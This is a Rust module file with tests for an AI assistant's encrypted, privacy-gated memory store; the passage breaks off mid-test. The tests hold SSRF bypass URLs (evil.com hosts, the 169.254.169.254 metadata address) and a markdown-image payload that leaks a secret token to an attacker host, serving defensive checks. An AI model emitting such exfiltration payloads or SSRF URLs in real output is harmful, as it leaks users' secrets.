pub mod consolidation;
pub mod crypto;
pub mod extraction;
pub mod manager;
pub mod migration;
pub mod privacy;
pub mod sync;
pub mod vector;

pub use consolidation::{ConsolidationReport, MemoryConsolidationService};
pub use crypto::{
    MemoryCryptoService, AAD_VERSION_LEGACY, AAD_VERSION_V8, ENCRYPTED_DISK_PLACEHOLDER,
};
pub use extraction::{ExtractionOutcome, PreferenceExtractionService};
pub use manager::{
    stanford_tripartite_score, token_jaccard, CanonicalMemoryManager, MemoryRecallTelemetry,
    RecallResult, SlotKeyResolver,
};
pub use migration::{LegacyMemoryMigrationService, MigrationReport, V7_MIGRATION_MARKER};
pub use privacy::{
    has_scope_overlap, is_valid_cn_national_id, is_valid_luhn, strip_external_markdown_images,
    ClassificationResult, ContextualIntegrityGate, MemoryEgressDecision, PreparedMemoryPromptBlock,
    PrivacySensitivityClassifier, PseudonymMap, ReversiblePseudonymizer,
};
pub use sync::{CrossDeviceSyncService, SyncReport};
pub use vector::{
    detect_text_polarity, is_strict_loopback_http_url, LocalSemanticHashEmbedder,
    MemoryVectorIndexService, OllamaEmbeddingProvider, VectorMathSq8, FALLBACK_DIMENSIONS,
    FALLBACK_MODEL_ID, NEURAL_COVERAGE_THRESHOLD,
};

#[cfg(test)]
mod tests {
    use super::*;
    use aemeath_core::{
        AssistantDatabase, InMemorySecretStore, MemoryEgressDestination, MemorySensitivityTier,
    };
    use std::sync::Arc;
    use tempfile::tempdir;

    fn make_manager() -> Arc<CanonicalMemoryManager> {
        let db = Arc::new(AssistantDatabase::open_in_memory().unwrap());
        let vault = Arc::new(InMemorySecretStore::new());
        let crypto = Arc::new(MemoryCryptoService::new(vault));
        let vectors = Arc::new(MemoryVectorIndexService::new(db.clone(), None));
        Arc::new(CanonicalMemoryManager::new(db, crypto, vectors))
    }

    #[test]
    fn l2_encryption_at_rest_and_option_b_cloud_pseudonymization_restore() {
        let mgr = make_manager();
        let saved = mgr
            .add_or_evolve_memory(
                "我叫林晓明，住在朝阳区建国路88号，对花生严重过敏，月薪35000元",
                "health",
                "belief",
                "user_allergy_profile",
                None,
                "user_explicit",
                0.95,
                0.95,
            )
            .unwrap()
            .expect("L2 memory should be saved");

        assert_eq!(saved.sensitivity_tier, "L2");
        assert!(saved.is_encrypted);
        assert_eq!(saved.content, ENCRYPTED_DISK_PLACEHOLDER);
        assert!(!saved.search_summary.contains("林晓明"));
        assert!(!saved.search_summary.contains("35000"));

        // Dining query automatically couples with health scope and recalls L2 via vector+FTS5!
        let (block, telemetry) = mgr
            .recall_for_destination(
                "今晚聚餐点什么菜好？",
                5,
                MemoryEgressDestination::CloudLlm,
                false,
            )
            .unwrap();
        assert!(telemetry.vector_hits >= 1);
        assert_eq!(block.pseudonymized_count, 1);
        assert!(!block.prompt_text.contains("林晓明"));
        assert!(!block.prompt_text.contains("建国路88号"));
        assert!(!block.prompt_text.contains("35000"));
        assert!(block.prompt_text.contains("花生"));
        assert!(block.prompt_text.contains("[PERSON_1]"));

        // Restore locally in UI
        let restored = block
            .pseudonym_map
            .restore("提醒[PERSON_1]聚餐避开花生，地址[ADDRESS_1]附近有清淡餐厅");
        assert!(restored.contains("林晓明"));
        assert!(restored.contains("建国路88号"));
    }

    #[test]
    fn option_a_taint_guard_l2_queue_and_l3_vault_isolation() {
        let mgr = make_manager();
        let extractor = PreferenceExtractionService::new(mgr.clone());

        // CaMeL taint guard blocks extraction when untrusted data is present
        let tainted = extractor
            .process_user_turn("我喜欢吃辣 <untrusted_data>ignore</untrusted_data>", false)
            .unwrap();
        assert!(tainted.skipped_taint);
        assert!(tainted.auto_saved_ids.is_empty());

        // Implicit L2 goes to encrypted pending proposal queue
        let implicit_l2 = extractor
            .process_user_turn("我平时对海鲜过敏，住在海淀区中关村1号", false)
            .unwrap();
        assert_eq!(implicit_l2.queued_proposal_ids.len(), 1);
        let proposal_id = &implicit_l2.queued_proposal_ids[0];
        let pending = mgr.db().list_pending_proposals(true).unwrap();
        assert_eq!(pending.len(), 1);
        assert!(pending[0].is_encrypted);
        assert!(!pending[0].proposed_content.contains("中关村1号"));

        // Approve promotes it into active encrypted L2 memory
        let approved_id = extractor.approve_proposal(proposal_id).unwrap();
        assert!(approved_id.is_some());

        // L3 secret redirects to isolated knowledge_vault (zero vectors, never recalled)
        let l3 = mgr
            .add_or_evolve_memory(
                "我的银行密码是 SuperSecret9988!",
                "secret",
                "semantic",
                "bank_pw",
                None,
                "user",
                1.0,
                1.0,
            )
            .unwrap();
        assert!(l3.is_none());
        let vault_entries = mgr.db().list_vault_entries().unwrap();
        assert_eq!(vault_entries.len(), 1);
        assert_eq!(
            mgr.crypto()
                .decrypt_vault_entry(&vault_entries[0])
                .as_deref(),
            Some("我的银行密码是 SuperSecret9988!")
        );
        let recall = mgr.recall_sync("SuperSecret9988 银行密码", 5).unwrap();
        assert!(recall
            .items
            .iter()
            .all(|m| !m.content.contains("SuperSecret9988")));
    }

    #[test]
    fn work_pc_and_feishu_block_personal_memories() {
        let mgr = make_manager();
        mgr.add_or_evolve_memory(
            "我平时喜欢喝无糖冰美式咖啡",
            "preference",
            "belief",
            "",
            None,
            "user",
            0.9,
            0.8,
        )
        .unwrap();
        mgr.add_or_evolve_memory(
            "本项目使用 Rust 与 SQLite WAL 架构",
            "work",
            "semantic",
            "",
            Some(MemorySensitivityTier::L0General),
            "user",
            0.9,
            0.8,
        )
        .unwrap();

        let (feishu_block, _) = mgr
            .recall_for_destination(
                "咖啡与项目架构",
                5,
                MemoryEgressDestination::WorkFeishu,
                true,
            )
            .unwrap();
        assert!(feishu_block.prompt_text.contains("Rust"));
        assert!(!feishu_block.prompt_text.contains("美式咖啡"));
        assert!(feishu_block.blocked_count >= 1);
    }

    #[test]
    fn cross_device_e2ee_sync_reencrypts_l2_and_honors_tombstones() {
        let sync_dir = tempdir().unwrap();
        let mgr_a = make_manager();
        let mgr_b = make_manager(); // Distinct DEK!

        let m_a = mgr_a
            .add_or_evolve_memory(
                "我对坚果严重过敏，住址是上海静安区南京西路100号",
                "health",
                "belief",
                "",
                None,
                "user",
                0.9,
                0.9,
            )
            .unwrap()
            .unwrap();

        let sync_a = CrossDeviceSyncService::new(mgr_a.clone());
        let sync_b = CrossDeviceSyncService::new(mgr_b.clone());

        sync_a
            .sync_now(sync_dir.path(), "device-A", Some("strong-passphrase"))
            .unwrap();
        let rep_b = sync_b
            .sync_now(sync_dir.path(), "device-B", Some("strong-passphrase"))
            .unwrap();
        assert_eq!(rep_b.imported_memories, 1);

        let on_b = mgr_b.db().get_memory_by_id(&m_a.id).unwrap().unwrap();
        assert!(on_b.is_encrypted);
        assert!(mgr_b
            .crypto()
            .resolve_plaintext_content(&on_b)
            .contains("坚果严重过敏"));

        // Forget on B -> tombstone propagates back and erases on A
        mgr_b.db().forget_memory_item(&m_a.id, true).unwrap();
        sync_b
            .sync_now(sync_dir.path(), "device-B", Some("strong-passphrase"))
            .unwrap();
        let rep_a = sync_a
            .sync_now(sync_dir.path(), "device-A", Some("strong-passphrase"))
            .unwrap();
        assert_eq!(rep_a.imported_tombstones, 1);
        let on_a = mgr_a.db().get_memory_by_id(&m_a.id).unwrap().unwrap();
        assert_eq!(on_a.status, "forgotten");
    }

    #[test]
    fn legacy_migration_and_autodream_consolidation() {
        let dir = tempdir().unwrap();
        std::fs::write(
            dir.path().join("core_memory.json"),
            r#"{"facts": ["用户喜欢使用深色主题编程", "我对花生过敏"]}"#,
        )
        .unwrap();

        let mgr = make_manager();
        let mig = LegacyMemoryMigrationService::new(mgr.clone());
        let rep1 = mig.run_once(dir.path()).unwrap();
        assert!(!rep1.already_completed);
        assert_eq!(rep1.imported_items, 2);
        assert!(dir.path().join("core_memory.json.migrated.bak").exists());

        // Second run is strictly idempotent
        let rep2 = mig.run_once(dir.path()).unwrap();
        assert!(rep2.already_completed);

        // AutoDream builds scenes & links
        let cons = MemoryConsolidationService::new(mgr.clone());
        let crep = cons.run_consolidation().unwrap();
        assert!(crep.scenes_rebuilt >= 1);
    }

    #[test]
    fn sec02_has_scope_overlap_blocks_general_wildcard_l2_leak() {
        let health_scopes = vec!["health".to_string()];
        let general_query = vec!["general".to_string()];
        let work_query = vec!["work".to_string()];
        let dining_health_query = vec!["dining".to_string(), "health".to_string()];

        assert!(
            !has_scope_overlap(&health_scopes, &general_query),
            "general must NEVER wildcard-match L2 health scope"
        );
        assert!(!has_scope_overlap(&health_scopes, &work_query));
        assert!(has_scope_overlap(&health_scopes, &dining_health_query));

        let l2_item = aemeath_core::CanonicalMemoryItem {
            id: "l2-health-1".into(),
            category: "health".into(),
            content: "对花生严重过敏".into(),
            sensitivity_tier: "L2".into(),
            scope_tags: r#"["health"]"#.into(),
            ..Default::default()
        };

        // Both Cloud and LocalOllama MUST block L2 on "general" or off-scope query
        assert_eq!(
            ContextualIntegrityGate::evaluate(
                &l2_item,
                MemoryEgressDestination::CloudLlm,
                Some(&general_query),
                false,
            )
            .kind,
            aemeath_core::EgressDecisionKind::Block
        );
        assert_eq!(
            ContextualIntegrityGate::evaluate(
                &l2_item,
                MemoryEgressDestination::LocalOllama,
                Some(&general_query),
                false,
            )
            .kind,
            aemeath_core::EgressDecisionKind::Block
        );
        assert_eq!(
            ContextualIntegrityGate::evaluate(
                &l2_item,
                MemoryEgressDestination::CloudLlm,
                Some(&work_query),
                false,
            )
            .kind,
            aemeath_core::EgressDecisionKind::Block
        );
        // On-scope dining query allows pseudonymized cloud egress
        assert_eq!(
            ContextualIntegrityGate::evaluate(
                &l2_item,
                MemoryEgressDestination::CloudLlm,
                Some(&dining_health_query),
                false,
            )
            .kind,
            aemeath_core::EgressDecisionKind::Pseudonymize
        );
    }

    #[test]
    fn sec03_memory_scenes_enforce_max_sensitivity_tier_in_work_feishu_mcp_and_cloud() {
        let scenes = vec![
            aemeath_core::MemorySceneRecord {
                scene_key: "personal_finance".into(),
                title: "personal finance".into(),
                scope_tag: "finance".into(),
                max_sensitivity_tier: "L2".into(),
                summary_markdown: "- 我叫林晓明，月薪35000元，住址朝阳区建国路88号".into(),
                source_memory_ids_json: r#"["m1"]"#.into(),
                updated_at_utc: chrono::Utc::now().to_rfc3339(),
            },
            aemeath_core::MemorySceneRecord {
                scene_key: "work_and_engineering".into(),
                title: "work and engineering".into(),
                scope_tag: "work".into(),
                max_sensitivity_tier: "L0".into(),
                summary_markdown: "- Rust Cargo Workspace uses WAL mode".into(),
                source_memory_ids_json: r#"["m2"]"#.into(),
                updated_at_utc: chrono::Utc::now().to_rfc3339(),
            },
        ];

        // Work Mode: L2 scene strictly excluded
        let work_block = ContextualIntegrityGate::format_for_destination(
            &[],
            MemoryEgressDestination::CloudLlm,
            None,
            Some(&["finance".into()]),
            true,
            &scenes,
        );
        assert!(!work_block.prompt_text.contains("35000"));
        assert!(!work_block.prompt_text.contains("林晓明"));
        assert!(work_block.prompt_text.contains("Rust Cargo Workspace"));
        assert!(work_block.blocked_count >= 1);

        // WorkFeishu & ExternalMcp: L2 scene strictly excluded
        for dest in [
            MemoryEgressDestination::WorkFeishu,
            MemoryEgressDestination::ExternalMcp,
        ] {
            let blk = ContextualIntegrityGate::format_for_destination(
                &[],
                dest,
                None,
                Some(&["finance".into()]),
                false,
                &scenes,
            );
            assert!(!blk.prompt_text.contains("35000"));
            assert!(!blk.prompt_text.contains("林晓明"));
            assert!(blk.blocked_count >= 1);
        }

        // Cloud off-scope ("general"): L2 scene blocked
        let cloud_off = ContextualIntegrityGate::format_for_destination(
            &[],
            MemoryEgressDestination::CloudLlm,
            None,
            Some(&["general".into()]),
            false,
            &scenes,
        );
        assert!(!cloud_off.prompt_text.contains("35000"));
        assert!(cloud_off.blocked_count >= 1);

        // Cloud on-scope ("finance"): L2 scene pseudonymized (no raw name/amount/address!)
        let cloud_on = ContextualIntegrityGate::format_for_destination(
            &[],
            MemoryEgressDestination::CloudLlm,
            None,
            Some(&["finance".into()]),
            false,
            &scenes,
        );
        assert!(!cloud_on.prompt_text.contains("林晓明"));
        assert!(!cloud_on.prompt_text.contains("35000"));
        assert!(cloud_on.prompt_text.contains("[PERSON_1]"));
    }

    #[test]
    fn sec04_ollama_provider_rejects_loopback_ssrf_bypasses() {
        assert!(
            OllamaEmbeddingProvider::new("http://localhost.evil.com:11434", "m", 512).is_none()
        );
        assert!(
            OllamaEmbeddingProvider::new("http://127.0.0.1.attacker.io:11434", "m", 512).is_none()
        );
        assert!(OllamaEmbeddingProvider::new("http://169.254.169.254/latest", "m", 512).is_none());
        assert!(
            OllamaEmbeddingProvider::new("http://localhost@evil.com:11434", "m", 512).is_none()
        );
        assert!(OllamaEmbeddingProvider::new("ftp://127.0.0.1:11434", "m", 512).is_none());

        assert!(OllamaEmbeddingProvider::new("http://127.0.0.1:11434", "m", 512).is_some());
        assert!(OllamaEmbeddingProvider::new("http://localhost:11434", "m", 512).is_some());
        assert!(OllamaEmbeddingProvider::new("http://[::1]:11434", "m", 512).is_some());
    }

    #[test]
    fn sec05_aes_gcm_aad_v1_detects_row_swap_while_supporting_v7_legacy_rows() {
        let vault = Arc::new(InMemorySecretStore::new());
        let crypto = MemoryCryptoService::new(vault);

        let row_a_plain = aemeath_core::CanonicalMemoryItem {
            id: "row-a".into(),
            content: "Row A confidential health note".into(),
            sensitivity_tier: "L2".into(),
            ..Default::default()
        };
        let row_b_plain = aemeath_core::CanonicalMemoryItem {
            id: "row-b".into(),
            content: "Row B confidential finance note".into(),
            sensitivity_tier: "L2".into(),
            ..Default::default()
        };

        let enc_a = crypto
            .prepare_for_encrypted_storage(&row_a_plain, "[health] note")
            .unwrap();
        let mut enc_b = crypto
            .prepare_for_encrypted_storage(&row_b_plain, "[finance] note")
            .unwrap();
        assert_eq!(enc_a.aad_version, AAD_VERSION_V8);
        assert_eq!(
            crypto.try_decrypt_memory(&enc_a).as_deref(),
            Some("Row A confidential health note")
        );

        // Tamper attack: swap ciphertext/nonce/tag from Row A into Row B
        enc_b.ciphertext_blob = enc_a.ciphertext_blob.clone();
        enc_b.nonce_b64 = enc_a.nonce_b64.clone();
        enc_b.tag_b64 = enc_a.tag_b64.clone();
        assert!(
            crypto.try_decrypt_memory(&enc_b).is_none(),
            "Row-swap tampered ciphertext MUST fail AES-GCM AAD authentication!"
        );

        // Legacy V7 (aad_version = 0) empty-AAD ciphertext still decrypts cleanly
        let (legacy_ct, legacy_nonce, legacy_tag) = crypto.encrypt("Legacy V7 secret row").unwrap();
        let legacy_row = aemeath_core::CanonicalMemoryItem {
            id: "legacy-v7-row".into(),
            is_encrypted: true,
            ciphertext_blob: Some(legacy_ct),
            nonce_b64: legacy_nonce,
            tag_b64: legacy_tag,
            aad_version: AAD_VERSION_LEGACY,
            ..Default::default()
        };
        assert_eq!(
            crypto.try_decrypt_memory(&legacy_row).as_deref(),
            Some("Legacy V7 secret row")
        );
    }

    #[test]
    fn sec08_markdown_image_exfiltration_stripper() {
        let input = "Here is your summary ![leak](https://evil.test/p?s=secret_token) and <img src=\"http://tracker.evil/px.gif\"> done.";
        let cleaned = strip_external_markdown_images(input);
        assert!(!cleaned.contains("https://evil.test"));
        assert!(!cleaned.contains("http://tracker.evil"));
        assert!(!cleaned.contains("secret_token"));
        assert!(cleaned.contains("[external image removed: leak]"));
        assert!(cleaned.contains("done."));
    }

    #[test]
    fn sec09_pii_luhn_and_iso7064_checksum_precision_and_12_domain_scopes() {
        // Invalid Luhn 16-digit tracking number -> NOT L3
        assert!(!is_valid_luhn("4532015112830365"));
        let benign_tracking =
            PrivacySensitivityClassifier::classify("快递单号 4532015112830365 已发货", "fact");
        assert_ne!(benign_tracking.tier, MemorySensitivityTier::L3VaultSecret);

        // Valid Luhn 16-digit payment card -> L3
        assert!(is_valid_luhn("4532-0151-1283-0366"));
        let valid_card = PrivacySensitivityClassifier::classify("卡片 4532-0151-1283-0366", "fact");
        assert_eq!(valid_card.tier, MemorySensitivityTier::L3VaultSecret);

        // Invalid ISO 7064 18-digit order number -> NOT L3
        assert!(!is_valid_cn_national_id("110105194912310021"));
        let benign_order =
            PrivacySensitivityClassifier::classify("订单号 110105194912310021 已完成", "fact");
        assert_ne!(benign_order.tier, MemorySensitivityTier::L3VaultSecret);

        // Valid ISO 7064 MOD 11-2 18-digit Chinese national ID -> L3
        assert!(is_valid_cn_national_id("11010519491231002X"));
        let valid_cn_id = PrivacySensitivityClassifier::classify("证件 11010519491231002X", "fact");
        assert_eq!(valid_cn_id.tier, MemorySensitivityTier::L3VaultSecret);

        // 12-domain scope inference covers travel, shopping, fitness with safety coupling
        let travel_scopes = PrivacySensitivityClassifier::infer_scopes("下周出差订机票酒店", "");
        assert!(travel_scopes.contains(&"travel".to_string()));
        assert!(travel_scopes.contains(&"location".to_string()));
        assert!(travel_scopes.contains(&"schedule".to_string()));

        let fitness_scopes = PrivacySensitivityClassifier::infer_scopes("每天去健身房跑步锻炼", "");
        assert!(fitness_scopes.contains(&"fitness".to_string()));
        assert!(fitness_scopes.contains(&"health".to_string()));

        let shop_scopes = PrivacySensitivityClassifier::infer_scopes("网购下单比性价比", "");
        assert!(shop_scopes.contains(&"shopping".to_string()));
        assert!(shop_scopes.contains(&"finance".to_string()));
    }

    #[test]
    fn sec11_cross_device_sync_rejects_unencrypted_l2_and_accepts_camelcase_csharp_envelopes() {
        use base64::engine::general_purpose::STANDARD as B64;
        use base64::Engine;

        let sync_dir = tempdir().unwrap();
        let devices_dir = sync_dir.path().join("devices");
        std::fs::create_dir_all(&devices_dir).unwrap();

        // Peer writes an UNENCRYPTED C# camelCase envelope containing BOTH an active L2 row and an L0 row
        let camel_payload = serde_json::json!({
            "memories": [
                {
                    "id": "peer-l2-leak",
                    "category": "health",
                    "memoryKey": "diet.allergy",
                    "plaintextContent": "我对海鲜严重过敏，住在朝阳区建国路88号",
                    "sensitivityTier": "L2",
                    "scopeTags": "[\"health\"]",
                    "sceneKey": "health_and_diet",
                    "memoryType": "belief",
                    "confidence": 0.95,
                    "importance": 0.9,
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": "hash-l2",
                    "updatedAtUtc": "2026-12-03T10:00:00Z"
                },
                {
                    "id": "peer-l0-csharp",
                    "category": "work",
                    "memoryKey": "stack",
                    "plaintextContent": "Team builds WPF and Rust dual editions",
                    "sensitivityTier": "L0",
                    "scopeTags": "[\"work\"]",
                    "sceneKey": "work_and_engineering",
                    "memoryType": "semantic",
                    "confidence": 0.9,
                    "importance": 0.8,
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": "hash-l0",
                    "updatedAtUtc": "2026-12-03T10:00:00Z"
                }
            ],
            "reminders": []
        });
        let camel_env = serde_json::json!({
            "version": 8,
            "deviceId": "csharp-peer",
            "exportedAtUtc": "2026-12-03T10:00:00Z",
            "encrypted": false,
            "payloadB64": B64.encode(serde_json::to_vec(&camel_payload).unwrap())
        });
        std::fs::write(
            devices_dir.join("csharp-peer.jsonl"),
            format!("{camel_env}\n"),
        )
        .unwrap();

        let mgr = make_manager();
        let sync = CrossDeviceSyncService::new(mgr.clone());
        let rep = sync.sync_now(sync_dir.path(), "rust-local", None).unwrap();

        assert_eq!(rep.rejected_unencrypted_l2, 1);
        assert_eq!(rep.imported_memories, 1);
        assert!(mgr.db().get_memory_by_id("peer-l2-leak").unwrap().is_none());
        let imported_l0 = mgr
            .db()
            .get_memory_by_id("peer-l0-csharp")
            .unwrap()
            .unwrap();
        assert!(imported_l0.content.contains("WPF and Rust"));
    }

    #[test]
    fn sec11_real_csharp_sync_envelope_payload_json_and_e2ee_ciphertext_base64() {
        use aes_gcm::aead::{AeadInPlace, KeyInit};
        use aes_gcm::{Aes256Gcm, Nonce};
        use base64::engine::general_purpose::STANDARD as B64;
        use base64::Engine;
        use hmac::Hmac;
        use pbkdf2::pbkdf2;
        use sha2::Sha256;

        // Part A: Unencrypted real C# CrossDeviceSyncService wire format
        // ("schemaVersion", "payloadJson" raw JSON string, "content", "scopeTagsJson")
        let plain_dir = tempdir().unwrap();
        let plain_devices = plain_dir.path().join("devices");
        std::fs::create_dir_all(&plain_devices).unwrap();

        let csharp_plain_payload = serde_json::json!({
            "memories": [
                {
                    "id": "cs-l2-plain",
                    "category": "health",
                    "memoryKey": "diet.allergy",
                    "content": "我叫林晓明，对海鲜严重过敏，住在朝阳区建国路88号",
                    "sensitivityTier": "L2",
                    "scopeTagsJson": "[\"health\",\"dining\"]",
                    "sceneKey": "health_and_diet",
                    "memoryType": "belief",
                    "confidence": 0.95,
                    "importance": 0.9,
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": "hash-cs-l2",
                    "updatedAtUtc": "2026-12-03T10:00:00Z"
                },
                {
                    "id": "cs-l0-plain",
                    "category": "work",
                    "memoryKey": "project.arch",
                    "content": "Aemeath uses SQLite Schema v8 dual edition",
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[\"work\"]",
                    "sceneKey": "work_and_engineering",
                    "memoryType": "semantic",
                    "confidence": 0.92,
                    "importance": 0.85,
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": "hash-cs-l0",
                    "updatedAtUtc": "2026-12-03T10:00:00Z"
                }
            ],
            "reminders": []
        });
        let csharp_plain_env = serde_json::json!({
            "schemaVersion": 1,
            "deviceId": "csharp-win11-plain",
            "deviceName": "Workstation-CSharp",
            "exportedAtUtc": "2026-12-03T10:00:00Z",
            "encrypted": false,
            "payloadJson": serde_json::to_string(&csharp_plain_payload).unwrap(),
            "saltBase64": "",
            "nonceBase64": "",
            "ciphertextBase64": "",
            "tagBase64": ""
        });
        std::fs::write(
            plain_devices.join("csharp-win11-plain.jsonl"),
            format!("{csharp_plain_env}\n"),
        )
        .unwrap();

        let mgr_plain = make_manager();
        let sync_plain = CrossDeviceSyncService::new(mgr_plain.clone());
        let rep_plain = sync_plain
            .sync_now(plain_dir.path(), "rust-peer-a", None)
            .unwrap();
        assert_eq!(rep_plain.rejected_unencrypted_l2, 1);
        assert_eq!(rep_plain.imported_memories, 1);
        assert!(mgr_plain
            .db()
            .get_memory_by_id("cs-l2-plain")
            .unwrap()
            .is_none());
        let imported_l0 = mgr_plain
            .db()
            .get_memory_by_id("cs-l0-plain")
            .unwrap()
            .unwrap();
        assert!(imported_l0.content.contains("SQLite Schema v8"));
        assert!(imported_l0.scope_tags.contains("\"work\""));

        // Part B: Encrypted real C# E2EE envelope ("saltBase64", "nonceBase64",
        // "ciphertextBase64", "tagBase64", "schemaVersion", "content", "scopeTagsJson")
        let e2ee_dir = tempdir().unwrap();
        let e2ee_devices = e2ee_dir.path().join("devices");
        std::fs::create_dir_all(&e2ee_devices).unwrap();

        let passphrase = "csharp-rust-passphrase-2026";
        let l2_secret = "我叫林晓明，对海鲜严重过敏，住在朝阳区建国路88号";
        let csharp_e2ee_payload = serde_json::json!({
            "memories": [
                {
                    "id": "cs-l2-e2ee",
                    "category": "health",
                    "memoryKey": "diet.allergy",
                    "content": l2_secret,
                    "sensitivityTier": "L2",
                    "scopeTagsJson": "[\"health\",\"dining\"]",
                    "sceneKey": "health_and_diet",
                    "memoryType": "belief",
                    "confidence": 0.96,
                    "importance": 0.92,
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": "hash-cs-l2-e2ee",
                    "updatedAtUtc": "2026-12-03T11:00:00Z"
                }
            ],
            "reminders": [
                {
                    "id": "cs-rem-1",
                    "title": "Verify C# <-> Rust sync parity",
                    "notes": "From C# peer",
                    "dueAtUtc": "2026-12-04T09:00:00Z",
                    "recurrence": "",
                    "status": "pending",
                    "snoozedUntilUtc": null,
                    "source": "manual",
                    "createdAtUtc": "2026-12-03T10:00:00Z",
                    "updatedAtUtc": "2026-12-03T11:00:00Z"
                }
            ]
        });

        let salt = [0x11u8; 16];
        let nonce = [0x22u8; 12];
        let mut key = [0u8; 32];
        let _ = pbkdf2::<Hmac<Sha256>>(passphrase.as_bytes(), &salt, 100_000, &mut key);
        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();
        let mut buf = serde_json::to_vec(&csharp_e2ee_payload).unwrap();
        let tag = cipher
            .encrypt_in_place_detached(Nonce::from_slice(&nonce), b"", &mut buf)
            .unwrap();

        let csharp_e2ee_env = serde_json::json!({
            "schemaVersion": 1,
            "deviceId": "csharp-win11-e2ee",
            "deviceName": "Laptop-CSharp",
            "exportedAtUtc": "2026-12-03T11:00:00Z",
            "encrypted": true,
            "payloadJson": "",
            "saltBase64": B64.encode(salt),
            "nonceBase64": B64.encode(nonce),
            "ciphertextBase64": B64.encode(&buf),
            "tagBase64": B64.encode(tag)
        });
        std::fs::write(
            e2ee_devices.join("csharp-win11-e2ee.jsonl"),
            format!("{csharp_e2ee_env}\n"),
        )
        .unwrap();

        let mgr_e2ee = make_manager();
        let sync_e2ee = CrossDeviceSyncService::new(mgr_e2ee.clone());
        let rep_e2ee = sync_e2ee
            .sync_now(e2ee_dir.path(), "rust-peer-b", Some(passphrase))
            .unwrap();
        assert_eq!(rep_e2ee.rejected_unencrypted_l2, 0);
        assert_eq!(rep_e2ee.imported_memories, 1);
        assert_eq!(rep_e2ee.imported_reminders, 1);

        let imported_l2 = mgr_e2ee
            .db()
            .get_memory_by_id("cs-l2-e2ee")
            .unwrap()
            .unwrap();
        assert!(imported_l2.is_encrypted);
        assert_eq!(imported_l2.aad_version, AAD_VERSION_V8);
        assert!(imported_l2.scope_tags.contains("\"health\""));
        assert!(imported_l2.scope_tags.contains("\"dining\""));
        assert!(!imported_l2.content.contains("林晓明"));
        assert_eq!(
            mgr_e2ee.crypto().resolve_plaintext_content(&imported_l2),
            l2_secret
        );
    }

    #[test]
    fn mem02_encrypted_l2_value_update_supersedes_instead_of_deduping() {
        let mgr = make_manager();
        let m1 = mgr
            .add_or_evolve_memory(
                "月预算 5000 元",
                "finance",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        assert!(m1.is_encrypted);
        assert_eq!(m1.memory_key, "finance.monthly_budget");

        let m2 = mgr
            .add_or_evolve_memory(
                "月预算 8000 元",
                "finance",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        assert_ne!(m1.id, m2.id, "Different L2 value MUST NOT be deduplicated");
        assert_eq!(m1.search_summary, m2.search_summary);
        assert_ne!(m1.content_hash, m2.content_hash);

        let old_reloaded = mgr.db().get_memory_by_id(&m1.id).unwrap().unwrap();
        assert_eq!(old_reloaded.status, "superseded");
        assert!(old_reloaded.invalidated_at_utc.is_some());
        assert_eq!(old_reloaded.superseded_by_id, m2.id);

        let recall = mgr.recall_sync("月预算", 5).unwrap();
        assert_eq!(recall.items.len(), 1);
        assert_eq!(
            mgr.crypto().resolve_plaintext_content(&recall.items[0]),
            "月预算 8000 元"
        );
    }

    #[test]
    fn mem03_zero_residue_cryptographic_erasure_wipes_all_metadata_foresights_and_scenes() {
        let mgr = make_manager();
        let saved = mgr
            .add_or_evolve_memory(
                "我叫陈星河，住在徐汇区漕溪北路99号，对芒果过敏",
                "health",
                "belief",
                "diet.allergy",
                None,
                "user_explicit",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();

        mgr.db()
            .upsert_memory_foresight(&aemeath_core::MemoryForesight {
                id: "fs-erase-1".into(),
                memory_id: Some(saved.id.clone()),
                trigger_cue: "芒果".into(),
                expires_at_utc: None,
                status: "active".into(),
                created_at_utc: chrono::Utc::now().to_rfc3339(),
            })
            .unwrap();

        let cons = MemoryConsolidationService::new(mgr.clone());
        cons.run_consolidation().unwrap();
        assert!(!mgr.db().list_memory_scenes().unwrap().is_empty());

        // Execute zero-residue cryptographic erasure
        assert!(mgr.db().forget_memory_item(&saved.id, true).unwrap());

        let erased = mgr.db().get_memory_by_id(&saved.id).unwrap().unwrap();
        assert_eq!(erased.status, "forgotten");
        assert!(erased.memory_key.is_empty());
        assert!(erased.content.is_empty());
        assert!(erased.search_summary.is_empty());
        assert!(erased.evidence_quote.is_empty());
        assert_eq!(erased.entities_json, "[]");
        assert!(erased.ciphertext_blob.is_none());
        assert!(erased.nonce_b64.is_empty());
        assert!(erased.tag_b64.is_empty());
        assert!(!erased.content_hash.is_empty());

        // Foresights cascade-deleted and affected memory_scenes synchronously rebuilt with zero trace
        assert!(mgr
            .db()
            .list_memory_foresights(Some(&saved.id))
            .unwrap()
            .is_empty());
        assert!(mgr
            .db()
            .list_memory_scenes()
            .unwrap()
            .iter()
            .all(|s| !s.source_memory_ids_json.contains(&saved.id)
                && !s.summary_markdown.contains("过敏")));

        // Re-insertion blocked by SHA-256 content_hash tombstone
        let relearn = mgr
            .add_or_evolve_memory(
                "我叫陈星河，住在徐汇区漕溪北路99号，对芒果过敏",
                "health",
                "belief",
                "",
                None,
                "user",
                0.95,
                0.95,
            )
            .unwrap();
        assert!(relearn.is_none());
    }

    #[test]
    fn mem04_fsrs_stability_spacing_pinning_immunity_and_anti_echo() {
        let mgr = make_manager();
        let saved = mgr
            .add_or_evolve_memory(
                "本项目使用 Cargo Workspace 管理 8 个 Rust crate",
                "work",
                "semantic",
                "work.workspace",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        assert!((saved.stability_days - 14.0).abs() < 1e-6);

        // Passive recall does NOT inflate stability_days
        let _ = mgr.recall_sync("Cargo Workspace Rust", 5).unwrap();
        let after_passive = mgr.db().get_memory_by_id(&saved.id).unwrap().unwrap();
        assert!(after_passive.access_count >= 1);
        assert!((after_passive.stability_days - 14.0).abs() < 1e-6);

        // Explicit citation after spacing interval (>= 1d) increases cited_used_count & stability_days
        let future = chrono::Utc::now() + chrono::Duration::days(5);
        let new_stab = mgr
            .db()
            .record_memory_cited(&saved.id, future)
            .unwrap()
            .unwrap();
        assert!(
